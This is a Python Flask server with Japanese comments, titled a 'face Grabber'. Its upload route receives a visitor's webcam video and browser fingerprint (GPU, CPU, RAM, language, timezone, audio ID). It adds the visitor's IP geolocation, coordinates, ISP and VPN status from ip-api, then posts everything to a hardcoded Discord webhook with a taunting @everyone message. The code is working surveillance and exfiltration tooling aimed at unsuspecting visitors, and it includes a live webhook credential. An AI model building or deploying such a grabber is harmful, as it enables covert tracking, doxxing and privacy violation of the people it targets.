import json
import requests
import os
from flask import Flask, render_template, request, jsonify
from datetime import datetime, timezone

app = Flask(__name__)

# ここにDiscordのWebhook URLを貼り付けてください
WEBHOOK_URL = "https://discord.com/api/webhooks/1470108908256493761/5Bi0WcX4vsCLi9M5326YUSHTEAhYKP0zolSpBQUQCAdQPW4LMtsqCqxQOj8ZIc2gjDCD"

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/upload', methods=['POST'])
def upload():
    try:
        # データの受け取り
        info_raw = request.form.get('info', '{}')
        info = json.loads(info_raw)
        video_file = request.files.get('video')
        target_ip = info.get('ip', 'Unknown')
        
        # ip-apiで詳細情報を取得
        geo_url = f"http://ip-api.com/json/{target_ip}?fields=66846719"
        geo = requests.get(geo_url).json()
        
        # フィールドの構築
        fields = [
            {"name": "🌐 [IPアドレス]", "value": f"`{target_ip}`", "inline": True},
            {"name": "📶 [回線種別]", "value": f"モバイル: `{geo.get('mobile')}` / VPN: `{geo.get('proxy')}`", "inline": True},
            {"name": "📍 [座標/住所]", "value": f"座標: `{geo.get('lat')}, {geo.get('lon')}`\n住所: `{geo.get('country')} {geo.get('city')}`\nISP: `{geo.get('isp')}`", "inline": False},
            {"name": "🌍 [ブラウザ/地域]", "value": f"ブラウザ: `{info.get('browser_type')}`\n言語: `{info.get('lang')}`\n地域(TZ): `{info.get('tz')}`", "inline": False},
            {"name": "💻 [ハードウェア]", "value": f"GPU: `{info.get('gpu')}`\nCPU: `{info.get('cores')}コア` / RAM: `{info.get('mem')}GB`", "inline": False},
            {"name": "🕵️ [偽装判定]", "value": f"Chrome系: `{info.get('is_chrome', 'Unknown')}` / Safari系: `{info.get('is_safari', 'Unknown')}`\nAudioID: `{info.get('audio_id', 'Unknown')}`", "inline": False}
        ]

        payload = {
            "content": "### ||@everyone|| [なにしてんのｗｗｗ]",
            "embeds": [{
                "title": "kanikama face Grabber BETA owner@kointyanotp",
                "color": 0xFFFFFF,
                "fields": fields,
                "timestamp": datetime.now(timezone.utc).isoformat()
            }]
        }

        # 送信処理
        if video_file:
            files = {"video": ("capture.webm", video_file.read(), "video/webm")}
            requests.post(WEBHOOK_URL, data={"payload_json": json.dumps(payload)}, files=files)
        else:
            requests.post(WEBHOOK_URL, json=payload)
            
        return jsonify({"status": "ok"})
    except Exception as e:
        print(f"Error occurred: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

if __name__ == '__main__':
    # Render環境用のポート設定
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)